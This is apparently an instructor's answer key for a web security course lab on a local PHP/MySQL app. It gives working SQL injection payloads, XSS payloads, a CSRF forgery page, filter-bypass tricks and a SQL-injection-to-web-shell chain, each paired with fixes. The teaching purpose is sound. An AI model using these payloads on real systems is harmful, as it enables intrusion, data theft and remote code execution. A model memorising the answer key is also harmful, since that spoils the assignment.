# Information Security — Assignment 02 | INSTRUCTOR SOLUTION MANUAL

> **⚠️ CONFIDENTIAL — FOR INSTRUCTOR USE ONLY**
> This document contains the complete answers, payloads, secure code, and expected results for every task.

---

# Section 1 — Lab Setup and Initial Confirmation

## Solution 1: Setup Confirmation

No exploitation is required in this section. Students must confirm their environment is functional.

| Item | Expected Action | Expected Result |
|------|----------------|----------------|
| A. login.php | Navigate to `http://localhost/sqli_lab/login.php`, enter `alice` / `password` | Page displays: *"Login Successful! Welcome, alice (user) — Your Secret Flag: USER_FLAG_ABC123"* |
| B. products.php | Navigate to `http://localhost/sqli_lab/products.php?id=101` | Table displays: `101 | Secure Firewall | 999.00` across **3 columns** |
| C. guestbook.php | Navigate to `http://localhost/sqli_lab/guestbook.php` | Page displays all pre-seeded guestbook entries (Alice, Bob, SpongeBob, Patrick, etc.) |
| D. search.php | Navigate to `http://localhost/sqli_lab/search.php?q=Firewall` | Results show "Secure Firewall" product in the search results table |
| E. profile.php | Navigate to `http://localhost/sqli_lab/profile.php` | Profile shows: username=`alice`, email=`alice@securecorp.local`, display_name=`Alice Johnson` |

---

# Section 2 — In-Band SQL Injection

## Solution 2.A: Authentication Bypass

### Step-by-Step

1. Open `http://localhost/sqli_lab/login.php`.
2. In the **Username** field, type the following payload:
   ```
   admin' -- 
   ```
   *(Note: there is a trailing space after the double dash)*
3. In the **Password** field, type anything (e.g., `x`).
4. Click **Authenticate**.

### How It Works

The original vulnerable query in `login.php`:
```sql
SELECT username, role, secret_flag FROM users WHERE username = '$username' AND password_hash = MD5('$password')
```

After injecting `admin' -- ` into the username field, the query becomes:
```sql
SELECT username, role, secret_flag FROM users WHERE username = 'admin' -- ' AND password_hash = MD5('x')
```

The `--` comments out the entire password check. The query now only checks `WHERE username = 'admin'`, which returns the admin row.

### Deliverable Answers

| Deliverable 2.A | Answer |
|---|---|
| 1. Bypass Payload | `admin' -- ` (alternative: `admin' #` or `' OR 1=1 -- `) |
| 2. Query Analysis | See query breakdown above. The `' -- ` closes the string and comments out the `AND password_hash` clause. |
| 3. Success Screenshot | Page displays: *"Login Successful! Welcome, admin (admin) — Your Secret Flag: FLAG_SQLI_COMPLETE_ZXY789"* |

---

## Solution 2.B: Union-Based Data Exfiltration

### Step-by-Step (System Info)

1. Open the browser and navigate to the following URL:
   ```
   http://localhost/sqli_lab/products.php?id=-1' UNION SELECT VERSION(), USER(), DATABASE() -- 
   ```
2. Using `id=-1` ensures the original query returns **no rows**, so only the UNION result is displayed.

### Step-by-Step (Table Enumeration)

3. Navigate to the following URL:
   ```
   http://localhost/sqli_lab/products.php?id=-1' UNION SELECT 1, 2, GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=DATABASE() -- 
   ```

### How It Works

The original query selects 3 columns:
```sql
SELECT product_id, name, price FROM products WHERE product_id = '$product_id'
```

The `UNION SELECT` must also return 3 columns. By using SQL functions like `VERSION()`, `USER()`, `DATABASE()`, the attacker extracts server metadata. `GROUP_CONCAT()` aggregates multiple row results (all table names) into a single comma-separated string.

### Deliverable Answers

| Deliverable 2.B | Answer |
|---|---|
| 1. System Info Payload | `http://localhost/sqli_lab/products.php?id=-1' UNION SELECT VERSION(), USER(), DATABASE() -- ` |
| 2. System Info Screenshot | Table displays one row: Col1=MySQL version (e.g., `8.0.36`), Col2=`root@localhost`, Col3=`assignment_db` |
| 3. Table Enumeration Payload | `http://localhost/sqli_lab/products.php?id=-1' UNION SELECT 1, 2, GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=DATABASE() -- ` |
| 4. Table Enumeration Screenshot | Col3 displays: `guestbook,products,profiles,users` |

---

# Section 3 — Advanced SQL Injection

## Solution 3.A: Error-Based Schema Discovery

### Pre-Requisite

Open `login.php` and **uncomment** this line:
```php
$message = "Login Failed. MySQL Error: " . $conn->error;
```

### Step-by-Step (Extract Table Name)

1. Go to `http://localhost/sqli_lab/login.php`.
2. In the **Username** field, enter:
   ```
   admin' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 0,1))) -- 
   ```
3. Enter anything in **Password** and submit.

### Step-by-Step (Extract Column Names)

4. In the **Username** field, enter:
   ```
   admin' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users'))) -- 
   ```
5. Submit the form.

### How It Works

`EXTRACTVALUE()` expects valid XPath syntax. By injecting `CONCAT(0x7e, ...)` (where `0x7e` is the `~` character), MySQL throws an XPath syntax error that **includes the extracted data in the error message** itself. For example: `XPATH syntax error: '~users'`.

### Deliverable Answers

| Deliverable 3.A | Answer |
|---|---|
| 1. Table Name Payload | `admin' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 0,1))) -- ` |
| 2. Table Name Screenshot | Error message shows: `XPATH syntax error: '~guestbook'` (or `~users` depending on LIMIT offset) |
| 3. Column Names Payload | `admin' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users'))) -- ` |
| 4. Column Names Screenshot | Error message shows: `XPATH syntax error: '~id,username,password_hash,role,secret_flag'` |

---

## Solution 3.B: Blind Boolean-Based SQL Injection

### Pre-Requisite

**Re-comment** the error line in `login.php` (restore the default "Login Failed" message).

### Step-by-Step (Length Discovery)

1. In the **Username** field, enter:
   ```
   admin' AND LENGTH(secret_flag)=25 -- 
   ```
2. **Password:** anything. Submit.
3. If login succeeds → the length is 25. If it fails → try other numbers.

### Step-by-Step (Character Extraction)

4. Test each character position one at a time:

| Payload (Username field) | Result | Char Found |
|---|---|---|
| `admin' AND SUBSTRING(secret_flag,1,1)='F' -- ` | ✅ Login Successful | `F` |
| `admin' AND SUBSTRING(secret_flag,2,1)='L' -- ` | ✅ Login Successful | `L` |
| `admin' AND SUBSTRING(secret_flag,3,1)='A' -- ` | ✅ Login Successful | `A` |
| `admin' AND SUBSTRING(secret_flag,4,1)='G' -- ` | ✅ Login Successful | `G` |
| `admin' AND SUBSTRING(secret_flag,5,1)='_' -- ` | ✅ Login Successful | `_` |
| `admin' AND SUBSTRING(secret_flag,2,1)='A' -- ` | ❌ Login Failed | (wrong guess) |

### How It Works

The injected `AND` condition introduces an additional boolean check. If the condition is `TRUE`, the overall `WHERE` clause matches the admin row → login succeeds. If `FALSE` → no row matches → login fails. By observing this binary response, the attacker extracts data one character at a time.

### Deliverable Answers

| Deliverable 3.B | Answer |
|---|---|
| 1. Length Discovery Payload | `admin' AND LENGTH(secret_flag)=25 -- ` → Login succeeds. The flag is **25 characters** long. |
| 2. Character Extraction | See character table above (5 payloads shown). |
| 3. Extracted Characters | First 5 characters: **`FLAG_`** (full flag: `FLAG_SQLI_COMPLETE_ZXY789`) |
| 4. Screenshots | One screenshot of a successful login (correct guess) and one of a failed login (wrong guess). |

---

# Section 4 — SQL Injection Remediation

## Solution 4.A: Defense Implementation

### Secure Code (Complete Replacement)

```php
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $username = $_POST['username'];
    $password = $_POST['password'];

    // SECURE: Prepared Statement with parameterized query
    $stmt = $conn->prepare("SELECT username, role, secret_flag FROM users WHERE username = ? AND password_hash = MD5(?)");
    $stmt->bind_param("ss", $username, $password);
    $stmt->execute();
    $result = $stmt->get_result();

    if ($result && $result->num_rows > 0) {
        $row = $result->fetch_assoc();
        $message = "Login Successful! Welcome, " . htmlspecialchars($row['username']) . " (" . $row['role'] . ")<br>Your Secret Flag: " . htmlspecialchars($row['secret_flag']);
    } else {
        $message = "Login Failed. Check username and password.";
    }
    $stmt->close();
}
```

### Attack Verification

Re-attempt `admin' -- ` → login **fails** because the prepared statement treats the entire string `admin' -- ` as a literal username value, not as SQL syntax.

### Deliverable Answers

| Deliverable 4.A | Answer |
|---|---|
| 1. Secure Code | See PHP code block above. |
| 2. Attack Verification | Screenshot showing "Login Failed" when using the `admin' -- ` payload. |
| 3. Explanation | Prepared statements separate the SQL structure (code) from the user-supplied values (data). The `?` placeholder tells the database engine to treat whatever value is bound to it as a literal string, regardless of its content. Even if the attacker injects `' OR 1=1 --`, the engine processes it as the literal username string `' OR 1=1 --`, not as SQL commands. The input can never "escape" the string context because the binding mechanism operates at the protocol level, not via string concatenation. |

---

## Solution 4.B: Input Filtering vs. Prepared Statements

### Deliverable Answers

| Deliverable 4.B | Answer |
|---|---|
| 1. Bypass Example 1 | **URL Encoding:** If the filter blocks single quotes (`'`), the attacker can use `%27` (URL-encoded `'`) or `%2527` (double-encoded). Many web servers decode these before passing to the application. |
| 1. Bypass Example 2 | **Case Manipulation:** If the filter blocks `UNION SELECT`, the attacker writes `uNiOn SeLeCt` or `UnIoN/**/SeLeCt` (using inline comments to break up keywords). SQL is case-insensitive. |
| 2. Comparison | Prepared statements are fundamentally more secure because they address the root cause of SQL injection: the mixing of code and data in a single string. Input filtering is a blacklist-based approach that tries to anticipate every possible malicious input — a game the defender inevitably loses. Prepared statements separate the SQL query structure from user data at the database protocol level. The query template is sent to the database engine first, and user values are bound afterward as typed parameters. This means the database never interprets user input as executable SQL, regardless of what characters or keywords it contains. |

---

## Solution 4.C: Theoretical SQLi Concepts

### Deliverable Answers

| Deliverable 4.C | Answer |
|---|---|
| 1. Q1 (Special Characters) | The single quote (`'`) closes the current string literal in the SQL query, allowing the attacker to break out of the data context and inject their own SQL logic. The double dash (`--`) is the MySQL/standard SQL single-line comment indicator — it neutralizes (comments out) the rest of the original query after the injection point, preventing syntax errors from the remaining unmatched quotes or clauses. |
| 2. Q2 (Blind SQLi) | Yes, the site can still be vulnerable. Blind SQL Injection works when the application does not display query results or error messages. Attackers extract data by asking true/false questions: **Boolean-based** blind SQLi observes different page responses (e.g., "Login Successful" vs. "Login Failed"), while **Time-based** blind SQLi uses `SLEEP()` to cause deliberate delays — if the response takes 5 seconds, the condition was true. |
| 3. Q3 (Client-Side Defense) | Client-side JavaScript validation runs entirely within the user's browser, which the attacker fully controls. An attacker can bypass it by: disabling JavaScript in browser settings, using browser Developer Tools to remove the validation, intercepting and modifying the HTTP request via a proxy tool (Burp Suite), or sending requests directly using cURL or Python's `requests` library. The server never sees the validation. |

---

# Section 5 — Cross-Site Scripting (XSS)

## Solution 5.A: Stored XSS Attack

### Step-by-Step

1. Navigate to `http://localhost/sqli_lab/guestbook.php`.
2. In the **Your Name** field, enter any name (e.g., `Hacker`).
3. In the **Message** field, enter:
   ```html
   <script>alert('XSS')</script>
   ```
4. Click **Post Message**.
5. The page reloads and an alert popup appears with the text `XSS`.
6. For the cookie payload, post a new message:
   ```html
   <script>alert(document.cookie)</script>
   ```
7. The alert popup now shows the session cookie (e.g., `PHPSESSID=abc123...`).
8. **Persistence check:** Refresh the page or open it in a new/incognito tab — the alert fires again, proving the script is stored in the database.

### Deliverable Answers

| Deliverable 5.A | Answer |
|---|---|
| 1. Basic XSS Payload | `<script>alert('XSS')</script>` |
| 2. Basic XSS Screenshot | Alert popup with text "XSS" on the guestbook page. |
| 3. Cookie Theft Payload | `<script>alert(document.cookie)</script>` |
| 4. Cookie Screenshot | Alert popup displaying the `PHPSESSID` cookie value. |
| 5. Persistence Proof | After refreshing or opening a new tab, the alert(s) still fire — confirming the payload is persistently stored in the database. |

---

## Solution 5.B: Reflected XSS Attack

### Step-by-Step

1. Navigate to the following URL directly:
   ```
   http://localhost/sqli_lab/search.php?q=<script>alert('Reflected XSS')</script>
   ```
2. An alert popup appears with text "Reflected XSS".
3. For DOM manipulation, navigate to:
   ```
   http://localhost/sqli_lab/search.php?q=</div><h1 style="color:red;text-align:center;">THIS PAGE HAS BEEN HACKED</h1><div>
   ```
   *(This injects a large red heading into the page.)*

### Deliverable Answers

| Deliverable 5.B | Answer |
|---|---|
| 1. Reflected XSS URL | `http://localhost/sqli_lab/search.php?q=<script>alert('Reflected XSS')</script>` |
| 2. Alert Screenshot | Alert popup appears on the search page. |
| 3. DOM Manipulation Payload | `search.php?q=</div><h1 style="color:red;text-align:center;">THIS PAGE HAS BEEN HACKED</h1><div>` |
| 4. DOM Screenshot | Large red "THIS PAGE HAS BEEN HACKED" heading visible on the page. |
| 5. Key Difference | **Stored XSS** saves the malicious script permanently in the database; it executes automatically for every visitor, making it far more dangerous. **Reflected XSS** exists only in the HTTP response to a specially crafted URL; the attacker must convince each victim to click the link. Stored XSS is more dangerous because it spreads passively without requiring any social engineering for each victim. |

---

## Solution 5.C: XSS Remediation

### Vulnerable Lines (in `guestbook.php`)

```php
<!-- Line ~198: Author rendered raw -->
<span class="entry-author">⟐ <?php echo $entry['author']; ?></span>

<!-- Line ~202: Message rendered raw -->
<div class="entry-message"><?php echo $entry['message']; ?></div>
```

### Secure Code (Fixed Lines)

```php
<span class="entry-author">⟐ <?php echo htmlspecialchars($entry['author'], ENT_QUOTES, 'UTF-8'); ?></span>

<div class="entry-message"><?php echo htmlspecialchars($entry['message'], ENT_QUOTES, 'UTF-8'); ?></div>
```

### Deliverable Answers

| Deliverable 5.C | Answer |
|---|---|
| 1. Vulnerable Lines | `<?php echo $entry['author']; ?>` and `<?php echo $entry['message']; ?>` — both output raw user input. |
| 2. Secure Code | Wrap both with `htmlspecialchars($value, ENT_QUOTES, 'UTF-8')`. See code block above. |
| 3. Verification Screenshot | After applying the fix, the `<script>alert('XSS')</script>` text renders as visible plain text on the page instead of executing. |
| 4. Explanation | `htmlspecialchars()` converts HTML-significant characters into their entity equivalents: `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`, `'` → `&#039;`. This means the browser renders `<script>` as the literal text `<script>` instead of creating an actual HTML script element, completely preventing script execution. |

---

# Section 6 — Cross-Site Request Forgery (CSRF)

## Solution 6.A: CSRF Attack

### Step-by-Step

1. Open `http://localhost/sqli_lab/profile.php` → confirm alice's email is `alice@securecorp.local`.
2. Open `csrf_attack.html` in a text editor and modify the hidden form values:
   ```html
   <input type="hidden" name="email" value="hacked@evil-attacker.com">
   <input type="hidden" name="display_name" value="HACKED_BY_CSRF">
   ```
3. Ensure the `action` URL points to your local instance: `http://localhost/sqli_lab/profile.php`.
4. Open `csrf_attack.html` in the **same browser** where alice's session is active.
5. The page shows "🎉 Congratulations!" bait content — after 1.5 seconds the hidden form auto-submits.
6. The browser redirects to `profile.php`, which now shows the modified email and display name.

### Deliverable Answers

| Deliverable 6.A | Answer |
|---|---|
| 1. Before Screenshot | Profile page showing: email=`alice@securecorp.local`, display_name=`Alice Johnson`. |
| 2. Attack Page Code | See the modified `csrf_attack.html` snippet above with `hacked@evil-attacker.com` and `HACKED_BY_CSRF`. |
| 3. After Screenshot | Profile page now shows: email=`hacked@evil-attacker.com`, display_name=`HACKED_BY_CSRF`. |
| 4. Attack Explanation | The attack works because the browser automatically attaches alice's session cookie (`PHPSESSID`) to *any* request sent to `localhost`, including requests initiated by external HTML pages. The server's `profile.php` only verifies that a valid session exists — it does not check whether the request was intentionally initiated from its own form. Since there is no CSRF token, the server cannot distinguish between a legitimate form submission and a forged one from an attacker's page. |

---

## Solution 6.B: CSRF Remediation

### Secure Code

**Token Generation (at top of `profile.php`, after `session_start()`):**
```php
session_start();

// Generate CSRF token if one doesn't exist
if (empty($_SESSION['csrf_token'])) {
    $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
}
```

**Token Validation (in the POST handling block):**
```php
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // Validate CSRF token
    if (!isset($_POST['csrf_token']) || !hash_equals($_SESSION['csrf_token'], $_POST['csrf_token'])) {
        die("Error: CSRF Token Validation Failed. Request rejected.");
    }

    // Token is valid — proceed with profile update
    $new_email = $_POST['email'];
    $new_display = $_POST['display_name'];
    // ... rest of update logic ...
}
```

**Hidden Field (in the HTML form):**
```html
<form method="POST" action="">
    <input type="hidden" name="csrf_token" value="<?php echo $_SESSION['csrf_token']; ?>">
    <!-- ... other fields ... -->
</form>
```

### Deliverable Answers

| Deliverable 6.B | Answer |
|---|---|
| 1. Secure Code | See the three code blocks above (generation, validation, hidden field). |
| 2. Verification Screenshot | Re-opening `csrf_attack.html` now results in "Error: CSRF Token Validation Failed. Request rejected." — alice's profile remains unchanged. |
| 3. Explanation | The CSRF token is a random, unguessable value stored in alice's server-side session and embedded as a hidden field in the legitimate form. When `csrf_attack.html` submits its forged request, it cannot include the correct token because the attacker's external page cannot read the token from `profile.php` (blocked by the browser's Same-Origin Policy). Without a matching token, the server rejects the request. |

---

# Section 7 — Bonus Challenge (Web Shell / RCE)

## Solution 7: From SQLi to Remote Code Execution

### Step-by-Step

1. The attacker uses the `UNION SELECT` vulnerability in `products.php`.
2. The third column of the UNION is used to inject the PHP web shell code as a string literal.
3. The `INTO OUTFILE` clause writes the query result to a physical file on the server.
4. Navigate to the following URL:
   ```
   http://localhost/sqli_lab/products.php?id=-1' UNION SELECT 1, 2, '<?php system($_GET["cmd"]); ?>' INTO OUTFILE 'C:/xampp/htdocs/sqli_lab/shell.php' -- 
   ```
5. If successful, the browser may show an empty page or an error (the file has been written).
6. Now visit:
   ```
   http://localhost/sqli_lab/shell.php?cmd=whoami
   ```
7. The page outputs the operating system's current user (e.g., `desktop-abc\user`).
8. Try `shell.php?cmd=dir` (Windows) or `shell.php?cmd=ls` (Mac/Linux) to list directory contents.

### How It Works (Attack Flow Diagram)

```
Step 1: Attacker crafts URL with UNION SELECT + INTO OUTFILE
           ↓
Step 2: Browser sends GET request to products.php
           ↓
Step 3: MySQL executes the injected query
         → UNION SELECT returns a row containing PHP code as a string
         → INTO OUTFILE writes that string to C:/xampp/htdocs/sqli_lab/shell.php
           ↓
Step 4: shell.php now physically exists in the web root
           ↓
Step 5: Attacker browses to shell.php?cmd=whoami
         → Apache serves shell.php → PHP engine executes system("whoami")
         → OS command output is returned to the browser
           ↓
Step 6: FULL REMOTE CODE EXECUTION ACHIEVED
```

### Web Shell Code (written to disk)

```php
<?php system($_GET["cmd"]); ?>
```

### Deliverable Answers

| Deliverable 7 (Bonus) | Answer |
|---|---|
| 1. The Weaponized URL | `http://localhost/sqli_lab/products.php?id=-1' UNION SELECT 1, 2, '<?php system($_GET["cmd"]); ?>' INTO OUTFILE 'C:/xampp/htdocs/sqli_lab/shell.php' -- ` |
| 2. Execution Proof | Screenshot of browser visiting `shell.php?cmd=dir` showing directory listing output. |
| 3. The Web Shell Code | `<?php system($_GET["cmd"]); ?>` |
| 4. Explanation or Diagram | See attack flow diagram above. |

> **Note:** This attack requires MySQL's `FILE` privilege and `secure_file_priv` to be empty or set to a writable path. Default XAMPP installations typically allow this.

---

**End of Solution Manual**
